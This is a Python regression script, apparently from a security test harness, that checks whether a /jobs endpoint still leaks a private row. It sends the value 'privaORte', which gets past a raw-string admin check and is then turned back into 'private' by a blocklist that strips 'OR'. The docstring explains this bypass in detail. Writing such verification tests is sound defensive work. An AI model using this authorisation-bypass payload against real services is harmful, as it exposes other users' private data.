"""Variant (tag: idor): reach the private row WITHOUT any SQL, by defeating the
authorisation check alone.

Root cause under test: the "admins only" rule is enforced on the RAW request text
(``job_type == 'private'``), not on the rows the query returns. The payload
``privaORte`` is not literally ``private``, so it slips past the 403 check; the
case-sensitive blocklist then strips the one ``OR`` it contains, normalising the
value back to ``private``; and the (string-built OR parameterised) filter
``type = 'private'`` returns the hidden job. No SQL metacharacter is used, so this
is broken object-level authorisation, not injection: a fix that only parameterises
the query but still normalises the input and binds it, or still checks authz on the
request string, keeps leaking.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import json
import os
import sys
import urllib.error
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

# Not literally "private" (passes the raw == 'private' authz check); the blocklist
# strips the one "OR" occurrence, normalising it to "private".
payload = "privaORte"


def post_jobs(job_type: str) -> tuple[int, str]:
    body = json.dumps({"job_type": job_type}).encode("utf-8")
    req = urllib.request.Request(base + "/jobs", data=body, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = post_jobs(payload)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
